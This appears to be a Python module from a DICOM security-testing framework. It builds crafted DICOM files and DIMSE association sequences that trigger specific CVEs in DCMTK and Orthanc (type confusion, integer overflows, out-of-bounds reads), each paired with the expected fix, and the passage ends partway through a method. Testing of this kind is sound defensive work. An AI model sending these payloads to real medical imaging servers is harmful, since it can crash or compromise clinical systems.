# SPDX-License-Identifier: GPL-2.0-only
from ._common import *


class _CVEAttacksQuery:

    # -------------------------------------------------------------------------
    # CVE-2024-28130: DCMTK type confusion in dcmpstat softcopy VOI LUT
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2024_28130_dcmtk_voi_lut_type_confusion() -> List[AttackResult]:
        """
        CVE-2024-28130: incorrect type conversion in DCMTK
        ``DVPSSoftcopyVOI_PList::createFromImage`` (dcmpstat, 3.6.8;
        TALOS-2024-1957).

        The code unconditionally casts the VOI LUT Sequence (0028,3010) element
        to ``DcmSequenceOfItems*``. A file that encodes (0028,3010) with a
        non-sequence VR (e.g. a byte string) makes the cast operate on the wrong
        object type → memory corruption / potential RCE. Faithful trigger:
        emit (0028,3010) as ``LO``/``UN`` rather than ``SQ``.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        for vr, name, blob in (
            (b'LO', 'lo_string', b'NOT_A_SEQUENCE_OBJECT'),
            (b'UN', 'un_bytes', b'\x00' * 16),
        ):
            elems = [
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 4),
                Element(0x0028, 0x0011, 'US', 4),
                Element(0x0028, 0x0100, 'US', 16),
                Element(0x0028, 0x0101, 'US', 16),
                Element(0x0028, 0x0102, 'US', 15),
                Element(0x0028, 0x0103, 'US', 0),
                # VOI LUT Sequence as a non-SQ VR — the type-confusion trigger.
                Element.raw(tag=0x00283010, vr=vr, value=blob),
                Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
            ]
            results.append(AttackResult(
                name=f'cve_2024_28130_{name}_voi_lut_not_sequence',
                category='cve',
                payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems),
                                                 EXPLICIT_LE),
                description=f'VOI LUT Sequence (0028,3010) encoded as {vr.decode()} '
                            'instead of SQ',
                expected_behavior='dcmpstat must type-check (0028,3010) before '
                                  'casting to a sequence',
                metadata={'cve': 'CVE-2024-28130', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': EXPLICIT_LE,
                          'bug_class': 'type-confusion',
                          'target_func': 'DVPSSoftcopyVOI_PList::createFromImage',
                          'target_field': '(0028,3010) VOI LUT Sequence'}
            ))

        # DCMTK 3.6.6 DVPSSoftcopyVOI_PList::read (dcmpstat/libsrc/dvpssvl.cc:75)
        # performs the same unchecked (DcmSequenceOfItems *)stack.top() cast on
        # Softcopy VOI LUT Sequence (0028,3110).
        softcopy_elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x00283110, vr=b'LO', value=b'NOT_A_SEQUENCE_OBJECT'),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
        ]
        results.append(AttackResult(
            name='cve_2024_28130_softcopy_voi_lut_not_sequence',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(softcopy_elems),
                                             EXPLICIT_LE),
            description='Softcopy VOI LUT Sequence (0028,3110) encoded as LO '
                        'instead of SQ (DVPSSoftcopyVOI_PList::read cast)',
            expected_behavior='dcmpstat must type-check (0028,3110) before '
                              'casting to DcmSequenceOfItems*',
            metadata={'cve': 'CVE-2024-28130', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'type-confusion',
                      'target_func': 'DVPSSoftcopyVOI_PList::read',
                      'target_field': '(0028,3110) Softcopy VOI LUT Sequence'}
        ))

        # DCMTK 3.6.6 DVPSSoftcopyVOI_PList::createFromImage (dvpssvl.cc:243-255)
        # also casts inner VOI LUT Sequence item elements (0028,3002) LUT
        # Descriptor and (0028,3006) LUT Data via *((DcmUnsignedShort *)(stack.top()))
        # and (0028,3004) LUT Explanation via *((DcmLongString *)(stack.top())).
        inner_item_body = CVEAttacks._ds_bytes([
            Element.raw(tag=0x00283002, vr=b'LO', value=b'WRONG_VR_DESC___'),
            Element.raw(tag=0x00283004, vr=b'US', value=b'\x41\x41'),
            Element.raw(tag=0x00283006, vr=b'LO', value=b'WRONG_VR_DATA___'),
        ])
        sq_item = (struct.pack('<HHI', 0xFFFE, 0xE000, len(inner_item_body))
                   + inner_item_body)
        inner_elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x00283010, vr=b'SQ', value=sq_item,
                        length=len(sq_item)),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
        ]
        results.append(AttackResult(
            name='cve_2024_28130_voi_lut_item_descriptor_wrong_vr',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(inner_elems),
                                             EXPLICIT_LE),
            description='VOI LUT Sequence (0028,3010) item encodes LUT '
                        'Descriptor (0028,3002) and LUT Data (0028,3006) as LO '
                        'and LUT Explanation (0028,3004) as US',
            expected_behavior='dcmpstat must verify element VR before '
                              'copy-assigning DcmUnsignedShort / DcmLongString',
            metadata={'cve': 'CVE-2024-28130', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'type-confusion',
                      'target_func': 'DVPSSoftcopyVOI_PList::createFromImage',
                      'target_field': '(0028,3002)/(0028,3004)/(0028,3006) inside (0028,3010)'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-5441..5445: Orthanc image-decoder batch (CERT/CC VU#536588)
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_5441_5445_orthanc_image_decoder() -> List[AttackResult]:
        """
        Orthanc ``DicomImageDecoder`` batch, CERT/CC VU#536588, fixed in 1.12.11.

        The crafted-DICOM members of the CVE-2026-5437..5445 batch that live in
        Orthanc's image pipeline (the meta-header OOB CVE-2026-5437 is handled
        by :meth:`cve_2026_5437_meta_header_oob`; the gzip/zip/Content-Length
        DoS members 5438/5439/5440 are HTTP-layer and out of scope for a DICOM
        payload):

          * CVE-2026-5441 — ``DecodePsmctRle1`` (Philips PMSCT_RLE1) OOB read
          * CVE-2026-5442 — frame-size integer overflow when dimensions arrive
            as ``UL`` instead of ``US`` → heap overflow
          * CVE-2026-5443 — PALETTE COLOR width×height 32-bit multiply overflow
          * CVE-2026-5444 — embedded PAM image dimension arithmetic overflow
          * CVE-2026-5445 — ``DecodeLookupTable`` palette index past LUT size
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        # CVE-2026-5442: Rows/Columns delivered with VR UL (4-byte) instead of
        # the expected US (2-byte). In Orthanc <= 1.12.10, DicomImageInformation
        # parsed Rows/Columns via ParseFirstUnsignedInteger without capping at
        # 65535 (the US maximum); 65536 × 65537 × 2 bytes overflows 32-bit
        # frame-size / pitch arithmetic.
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element.raw(tag=0x00280010, vr='UL', value=struct.pack('<I', 0x00010000)),  # Rows = 65536 as UL
            Element.raw(tag=0x00280011, vr='UL', value=struct.pack('<I', 0x00010001)),  # Columns = 65537 as UL
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        results.append(AttackResult(
            name='cve_2026_5442_01_dimensions_as_ul',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Rows/Columns encoded as UL (65536×65537 > US max 65535), '
                        'overflowing 32-bit frame-size arithmetic',
            expected_behavior='Decoder must reject Rows/Columns > 65535 and '
                              'bound frame-size arithmetic in 64-bit',
            metadata={'cve': 'CVE-2026-5442', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'integer-overflow',
                      'target_func': 'Orthanc::DicomImageInformation::GetFrameSize',
                      'target_field': '(0028,0010/0011) Rows/Columns VR UL'}
        ))

        # CVE-2026-5443: PALETTE COLOR in DecodeLookupTable where
        # pixelLength != target->GetWidth() * target->GetHeight() used 32-bit
        # unsigned multiplication in Orthanc <= 1.12.10. With paletteSize = 8
        # matching the 8-entry (16-byte) Red/Green/Blue LUT Data (so rc ==
        # paletteSize == 8 passes) and UL dimensions 65536×65537 (32-bit
        # product wraps to 65536), or 16-bit PALETTE COLOR where 2 * width *
        # height wraps 32-bit unsigned arithmetic.
        desc = struct.pack('<HHH', 8, 0, 8)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'PALETTE COLOR'),
            Element.raw(tag=0x00280010, vr='UL', value=struct.pack('<I', 0x00010000)),  # Rows = 65536
            Element.raw(tag=0x00280011, vr='UL', value=struct.pack('<I', 0x00010000)),  # Cols = 65536 (product wraps to 0)
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element(0x0028, 0x1101, 'US', desc),
            Element(0x0028, 0x1102, 'US', desc),
            Element(0x0028, 0x1103, 'US', desc),
            Element.raw(tag=0x00281201, vr='OW', value=b'\x00' * 16),
            Element.raw(tag=0x00281202, vr='OW', value=b'\x00' * 16),
            Element.raw(tag=0x00281203, vr='OW', value=b'\x00' * 16),
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        results.append(AttackResult(
            name='cve_2026_5443_01_palette_color_dim_overflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='PALETTE COLOR with consistent 8-entry LUT and 65536×65536 '
                        'dimensions whose 32-bit width*height product wraps to 0 '
                        'in DecodeLookupTable',
            expected_behavior='DecodeLookupTable must compute expectedSize in '
                              'uint64_t and validate dimensions',
            metadata={'cve': 'CVE-2026-5443', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'integer-overflow',
                      'target_func': 'Orthanc::DecodeLookupTable',
                      'target_field': '(0028,0010/0011) PALETTE COLOR dimensions'}
        ))

        # CVE-2026-5445: PALETTE COLOR pixel indices larger than the LUT size —
        # a small LUT (16 entries) with pixel values up to 255 indexes past the
        # table in DecodeLookupTable.
        desc16 = struct.pack('<HHH', 16, 0, 8)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'PALETTE COLOR'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element(0x0028, 0x1101, 'US', desc16),
            Element(0x0028, 0x1102, 'US', desc16),
            Element(0x0028, 0x1103, 'US', desc16),
            Element.raw(tag=0x00281201, vr='OW', value=b'\x00' * 32),
            Element.raw(tag=0x00281202, vr='OW', value=b'\x00' * 32),
            Element.raw(tag=0x00281203, vr='OW', value=b'\x00' * 32),
            # Pixel values 0xFF index well past a 16-entry LUT (4x4 = 16 bytes
            # in OB so pixelLength == width * height == 16).
            Element.raw(tag=0x7FE00010, vr='OB', value=b'\xFF' * 16),
        ]
        results.append(AttackResult(
            name='cve_2026_5445_01_palette_index_past_lut',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='PALETTE COLOR pixel indices (0xFF) exceed the 16-entry '
                        'palette LUT',
            expected_behavior='DecodeLookupTable must clamp/validate indices '
                              'against the LUT length',
            metadata={'cve': 'CVE-2026-5445', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'oob-read',
                      'target_func': 'DicomImageDecoder::DecodeLookupTable',
                      'target_field': '(7FE0,0010) palette index vs LUT size'}
        ))

        # CVE-2026-5444: embedded PAM (Netpbm) image in PamReader::ParseContent.
        # LookupIntegerParameter parses WIDTH/HEIGHT via boost::lexical_cast<int>
        # (so values > INT_MAX throw bad_lexical_cast). With WIDTH=65536,
        # HEIGHT=32768, DEPTH=1, MAXVAL=65535 (bytesPerChannel=2), both parse as
        # positive ints, pitch = 65536*1*2 = 131072, and 32-bit unsigned
        # pitch * height = 131072 * 32768 wraps to 0 — passing
        # content_.size() == header.size() + headerDelimiter.size() + 0 with an
        # empty body and then byte-swapping 4 GiB out of bounds!
        pam = (b'P7\n'
               b'WIDTH 65536\n'
               b'HEIGHT 32768\n'
               b'DEPTH 1\n'
               b'MAXVAL 65535\n'
               b'TUPLTYPE GRAYSCALE\n'
               b'ENDHDR\n')
        epd = EncapsulatedPixelData(transfer_syntax='1.2.840.10008.1.2.4.50')
        epd.clear_offset_table()
        epd.add_fragment(pam)
        pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                 value=epd.encode(), length=0xFFFFFFFF)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            pixel_elem,
        ]
        results.append(AttackResult(
            name='cve_2026_5444_01_embedded_pam_dim_overflow',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems),
                                             '1.2.840.10008.1.2.4.50'),
            description='Embedded PAM image with WIDTH=65536, HEIGHT=32768, '
                        'MAXVAL=65535 (bytesPerChannel=2) where 32-bit '
                        'pitch*height wraps to 0 and overruns 4 GiB in byte-swap',
            expected_behavior='PamReader::ParseContent must bound WIDTH/HEIGHT '
                              'to 65535 and compute pitch*height in uint64_t',
            metadata={'cve': 'CVE-2026-5444', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.4.50',
                      'bug_class': 'integer-overflow',
                      'target_func': 'Orthanc::PamReader::ParseContent',
                      'target_field': 'embedded PAM WIDTH/HEIGHT'}
        ))

        # CVE-2026-5441: Philips PMSCT_RLE1 decompression in DecodePsmctRle1.
        # ImageSource::Setup only calls DecodePsmctRle1 in the else-if branch
        # when (7FE0,0010) PixelData is ABSENT, and DecodePsmctRle1 reads the
        # compressed stream from private tag (07A1,100A) when (07A1,1011) is
        # "PMSCT_RLE1". Placing a truncated 0xA5 RLE escape / 0x5A delta escape
        # at the end of (07A1,100A) causes inbuffer[i+1]/inbuffer[i+2] to read
        # past the end of the heap buffer.
        rle_escape = b'\x01\x02\x5a\x34\x12' * 4 + b'\xa5\xff'  # ends mid-escape (i+2 == length)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 8),
            Element(0x0028, 0x0011, 'US', 8),
            Element(0x0028, 0x0100, 'US', 16),
            Element(0x0028, 0x0101, 'US', 16),
            Element(0x0028, 0x0102, 'US', 15),
            Element(0x0028, 0x0103, 'US', 0),
            # Philips ELSCINT1 private block: (07A1,100A) holds the RLE stream
            # and (07A1,1011) names PMSCT_RLE1; (7FE0,0010) must be absent so
            # ImageSource::Setup enters else-if (DecodePsmctRle1).
            Element.raw(tag=0x07a10010, vr='LO', value=b'ELSCINT1'),
            Element.raw(tag=0x07a1100a, vr='OB', value=rle_escape),
            Element.raw(tag=0x07a11011, vr='CS', value=b'PMSCT_RLE1'),
        ]
        results.append(AttackResult(
            name='cve_2026_5441_01_pmsct_rle1_escape_markers',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Philips PMSCT_RLE1 stream in (07a1,100a) without '
                        '(7fe0,0010) ending in a truncated 0xA5 escape marker '
                        'that reads past the buffer in DecodePsmctRle1',
            expected_behavior='DecodePsmctRle1 must check i + 2 < length before '
                              'reading escape operands from (07a1,100a)',
            metadata={'cve': 'CVE-2026-5441', 'product': 'Orthanc',
                      'cve_batch': 'CVE-2026-5437..5445', 'bug_class': 'oob-read',
                      'target_func': 'DicomImageDecoder::DecodePsmctRle1',
                      'target_field': '(07a1,100a) PMSCT_RLE1 data + (07a1,1011) PMSCT_RLE1'}
        ))

        return results

    # -------------------------------------------------------------------------
    # DCMTK 3.6.6 dcmnet / dcmdata / dcmimgle / dcmimage / dcmqrdb CVEs
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2021_41689_du_getstring_doelement() -> List[AttackResult]:
        """
        CVE-2021-41689 (and sibling CVE-2019-1010228): ``DU_getStringDOElement``
        in ``dcmnet/libsrc/diutil.cc:169`` (DCMTK <= 3.6.6).

        In DCMTK 3.6.6, ``DU_getStringDOElement`` declares an uninitialized
        ``char *aString;``, casts ``(DcmByteString *)stack.top()``, calls
        ``ec = elem->getString(aString);`` and immediately calls
        ``OFStandard::strlcpy(s, aString, bufsize);`` without checking ``ec``
        or initializing ``aString = NULL``. When ``(0008,0016)`` or
        ``(0008,0018)`` in a C-STORE dataset is encoded with a non-string VR
        (such as ``US`` under Explicit VR LE where ``dcmPreferVRFromDataDictionary``
        is ``OFFalse``), ``getString`` returns ``EC_IllegalCall`` and
        ``strlcpy`` dereferences uninitialized ``aString``. Overlong UID strings
        also exercise fixed ``DIC_UI`` stack buffers in callers.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        # Variant 1: (0008,0016) and (0008,0018) encoded with non-string VR US
        # and non-zero length so DU_getStringDOElement calls strlcpy on
        # uninitialized aString.
        nonstring_elems = [
            Element.raw(tag=0x00080016, vr=b'US', value=b'\x01\x02\x03\x04\x05\x06\x07\x08'),
            Element.raw(tag=0x00080018, vr=b'US', value=b'\x11\x12\x13\x14\x15\x16\x17\x18'),
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0010, 0x0010, 'PN', 'Doe^John'),
            Element(0x0010, 0x0020, 'LO', 'CVE202141689'),
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr=b'OW', value=b'\x00' * 16),
        ]
        results.append(AttackResult(
            name='cve_2021_41689_01_sop_uid_nonstring_vr_dataset',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(nonstring_elems), EXPLICIT_LE),
            description='SOP Class/Instance UID (0008,0016)/(0008,0018) encoded '
                        'with VR US in Explicit VR LE so DU_getStringDOElement '
                        'passes uninitialized aString to strlcpy',
            expected_behavior='DU_getStringDOElement must initialize aString and '
                              'check elem->getString(aString) before copying',
            metadata={'cve': 'CVE-2021-41689', 'related_cve': 'CVE-2019-1010228',
                      'product': 'DCMTK', 'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'uninitialized-pointer-deref',
                      'target_func': 'DU_getStringDOElement / DU_findSOPClassAndInstanceInDataSet',
                      'target_field': '(0008,0016)/(0008,0018) non-string VR US'}
        ))

        # Variant 2: Overlong (512-byte) SOP Class and Instance UIDs in dataset
        # probing fixed 64-byte DIC_UI caller buffers.
        overlong_uid = ('1.2.840.10008.' + ('1.' * 250))[:512]
        overlong_elems = [
            Element.raw(tag=0x00080016, vr=b'UI', value=overlong_uid.encode('ascii')),
            Element.raw(tag=0x00080018, vr=b'UI', value=overlong_uid.encode('ascii')),
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0010, 0x0010, 'PN', 'Doe^John'),
            Element(0x0010, 0x0020, 'LO', 'CVE202141689'),
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 4),
            Element(0x0028, 0x0011, 'US', 4),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr=b'OW', value=b'\x00' * 16),
        ]
        results.append(AttackResult(
            name='cve_2021_41689_02_overlong_sop_uid_dataset',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(overlong_elems), EXPLICIT_LE),
            description='512-byte SOP Class/Instance UIDs in C-STORE dataset '
                        'probing DU_getStringDOElement DIC_UI buffer bounds',
            expected_behavior='DU_getStringDOElement must bound-copy into DIC_UI',
            metadata={'cve': 'CVE-2021-41689', 'related_cve': 'CVE-2019-1010228',
                      'product': 'DCMTK', 'delivery_hint': 'cstore',
                      'transfer_syntax': EXPLICIT_LE,
                      'bug_class': 'buffer-overflow',
                      'target_func': 'DU_getStringDOElement',
                      'target_field': '(0008,0016)/(0008,0018) overlong UI'}
        ))

        return results

    @staticmethod
    def cve_2024_34508_34509_dimse_command_segfault() -> List[AttackResult]:
        """
        CVE-2024-34508 (dcmnet ``DIMSE_parseCmdObject`` / ``dimcmd.cc:getString``)
        and CVE-2024-34509 (dcmdata invalid DIMSE command-set segfault).

        Delivered as complete 3-step association sequences (A-ASSOCIATE-RQ ->
        command P-DATA-TF -> A-RELEASE-RQ) so the peer enters Sta6 and hands the
        command PDV to ``DIMSE_receiveCommand`` / ``DIMSE_parseCmdObject`` rather
        than aborting at Sta1 on an unassociated P-DATA-TF.
        """
        sop_class = SECONDARY_CAPTURE_SOP_CLASS_UID
        results = []

        # CVE-2024-34508: DIMSE command set containing a sequence/non-string
        # element or malformed string length on a command tag read by
        # dimcmd.cc:getString (where char *aString is uninitialized in 3.6.6).
        cmd_body_34508 = b''.join([
            CVEAttacks._dimse_ui(0x0000, 0x0002, sop_class),
            CVEAttacks._dimse_us(0x0000, 0x0100, 0x0001),  # C-STORE-RQ
            CVEAttacks._dimse_us(0x0000, 0x0110, 1),
            CVEAttacks._dimse_us(0x0000, 0x0700, 0x0002),
            CVEAttacks._dimse_us(0x0000, 0x0800, 0x0101),  # no dataset
            # Affected SOP Instance UID (0000,1000) containing an embedded
            # sequence delimiter / invalid structure inside the command set.
            struct.pack('<HHI', 0x0000, 0x1000, 8) + struct.pack('<HHI', 0xFFFE, 0xE0DD, 0),
            # Move Originator AE Title (0000,1030) with max 64-byte boundary.
            struct.pack('<HHI', 0x0000, 0x1030, 64) + (b'A' * 64),
        ])
        cmd_34508 = CVEAttacks._dimse_ul(0x0000, 0x0000, len(cmd_body_34508)) + cmd_body_34508
        steps_34508 = [
            CVEAttacks._associate_rq(sop_class, called_ae='STORESCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, cmd_34508),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2024_34508_01_dimse_cmd_parse_corrupt_elements',
            category='cve',
            payload=b''.join(steps_34508),
            description='Associated C-STORE-RQ command PDV with corrupted '
                        '(0000,1000)/(0000,1030) command elements targeting '
                        'DIMSE_parseCmdObject / dimcmd.cc:getString',
            expected_behavior='DIMSE_parseCmdObject must validate command-set '
                              'elements and check getString return values',
            metadata={'cve': 'CVE-2024-34508', 'related_cve': 'CVE-2024-34509',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'steps': steps_34508,
                      'bug_class': 'invalid-dimse-command',
                      'target_func': 'DIMSE_parseCmdObject / dimcmd.cc:getString'}
        ))

        # CVE-2024-34509: Invalid DIMSE CommandField (0xDEAD) with malformed
        # command dataset delivered after A-ASSOCIATE-RQ in Sta6.
        cmd_body_34509 = b''.join([
            CVEAttacks._dimse_ui(0x0000, 0x0002, sop_class),
            CVEAttacks._dimse_us(0x0000, 0x0100, 0xDEAD),  # Invalid CommandField
            CVEAttacks._dimse_us(0x0000, 0x0110, 1),
            CVEAttacks._dimse_us(0x0000, 0x0800, 0x0000),  # claims dataset follows
        ])
        cmd_34509 = CVEAttacks._dimse_ul(0x0000, 0x0000, len(cmd_body_34509)) + cmd_body_34509
        steps_34509 = [
            CVEAttacks._associate_rq(sop_class, called_ae='STORESCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, cmd_34509),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2024_34509_01_associated_invalid_dimse_command',
            category='cve',
            payload=b''.join(steps_34509),
            description='Associated DIMSE command PDV with invalid CommandField '
                        '0xDEAD and missing dataset PDV in Sta6',
            expected_behavior='SCP must reject unknown CommandField 0xDEAD '
                              'cleanly without segfaulting in dcmdata/dcmnet',
            metadata={'cve': 'CVE-2024-34509', 'related_cve': 'CVE-2024-34508',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'steps': steps_34509,
                      'bug_class': 'invalid-dimse-command',
                      'target_func': 'DIMSE_receiveCommand / DIMSE_parseCmdObject'}
        ))

        return results

    @staticmethod
    def cve_2025_9732_dcmtk_ybr_planar_oob() -> List[AttackResult]:
        """
        CVE-2025-9732: out-of-bounds read / memory corruption in DCMTK
        ``DiYBRPixelTemplate::convert`` (``dcmimage/include/dcmtk/dcmimage/diybrpxt.h:134``).

        In DCMTK 3.6.6, when ``PhotometricInterpretation`` is ``YBR_FULL``,
        ``SamplesPerPixel`` is 3, and ``PlanarConfiguration`` is 1, ``convert()``
        sets ``cb = y + planeSize`` and ``cr = cb + planeSize`` (where
        ``planeSize = Rows * Columns``) without checking that the input pixel
        buffer holds at least ``3 * planeSize`` samples. Supplying a 96-byte
        Pixel Data buffer for a 64×64 frame makes ``cb`` and ``cr`` read 4096
        and 8192 samples past the heap allocation.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        for idx, (bits, vr_name, label) in enumerate((
            (8, 'OB', 'u8_lut_branch'),
            (16, 'OW', 'u16_convert_branch'),
        ), 1):
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', 3),             # SamplesPerPixel = 3
                Element(0x0028, 0x0004, 'CS', 'YBR_FULL'),    # PhotometricInterpretation
                Element(0x0028, 0x0006, 'US', 1),             # PlanarConfiguration = 1
                Element(0x0028, 0x0010, 'US', 64),            # Rows = 64
                Element(0x0028, 0x0011, 'US', 64),            # Columns = 64 (planeSize=4096)
                Element(0x0028, 0x0100, 'US', bits),          # BitsAllocated
                Element(0x0028, 0x0101, 'US', bits),          # BitsStored
                Element(0x0028, 0x0102, 'US', bits - 1),      # HighBit
                Element(0x0028, 0x0103, 'US', 0),             # PixelRepresentation
                Element.raw(tag=0x7FE00010, vr=vr_name, value=b'\x40' * 96),
            ]
            results.append(AttackResult(
                name=f'cve_2025_9732_{idx:02d}_ybr_full_planar1_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
                description=f'YBR_FULL PlanarConfiguration=1 ({bits}-bit) with '
                            '64×64 geometry (planeSize=4096) but only 96 bytes '
                            'of Pixel Data',
                expected_behavior='DiYBRPixelTemplate::convert must verify '
                                  'InputCount >= Count before advancing cb/cr '
                                  'by planeSize',
                metadata={'cve': 'CVE-2025-9732', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': EXPLICIT_LE,
                          'bug_class': 'oob-read',
                          'target_func': 'DiYBRPixelTemplate::convert (diybrpxt.h)',
                          'target_field': '(7FE0,0010) PixelData vs (0028,0004)=YBR_FULL + (0028,0006)=1'}
            ))

        return results

    @staticmethod
    def cve_2025_25474_dcmtk_diinpxt_bits_overflow() -> List[AttackResult]:
        """
        CVE-2025-25474: buffer overflow in DCMTK ``DiInputPixelTemplate::convert``
        (``dcmimgle/include/dcmtk/dcmimgle/diinpxt.h:500``).

        When ``BitsStored`` / ``HighBit`` disagree with ``BitsAllocated`` and the
        stored ``PixelData`` buffer is shorter than ``Rows * Columns``, the
        bit-unpacking and sign-extension loops in ``diinpxt.h`` index out of
        bounds on the ``mask[bitsof_T1]`` table or pixel buffer.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        for idx, (bits_alloc, bits_stored, high_bit, label) in enumerate((
            (8, 16, 15, 'bits_stored_exceeds_u8'),
            (12, 16, 15, 'unaligned_case4_mask_oob'),
        ), 1):
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 256),
                Element(0x0028, 0x0011, 'US', 256),
                Element(0x0028, 0x0100, 'US', bits_alloc),
                Element(0x0028, 0x0101, 'US', bits_stored),
                Element(0x0028, 0x0102, 'US', high_bit),
                Element(0x0028, 0x0103, 'US', 1),
